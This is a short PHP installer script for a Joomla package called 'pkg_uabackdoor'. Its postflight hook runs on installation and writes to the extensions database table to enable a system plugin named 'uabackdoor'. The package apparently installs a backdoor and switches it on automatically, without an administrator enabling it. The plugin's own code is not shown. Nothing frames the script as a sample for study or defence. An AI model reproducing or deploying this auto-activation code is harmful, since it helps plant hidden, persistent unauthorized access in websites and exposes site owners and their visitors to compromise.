<?php
defined('_JEXEC') or die;
use Joomla\CMS\Factory;
class pkg_uabackdoorInstallerScript {
 public function postflight($type,$parent): void {
  $db=Factory::getDbo();$q=$db->getQuery(true)->update($db->quoteName('#__extensions'))->set($db->quoteName('enabled').' = 1')->where($db->quoteName('type').' = '.$db->quote('plugin'))->where($db->quoteName('folder').' = '.$db->quote('system'))->where($db->quoteName('element').' = '.$db->quote('uabackdoor'));$db->setQuery($q)->execute();
 }
}
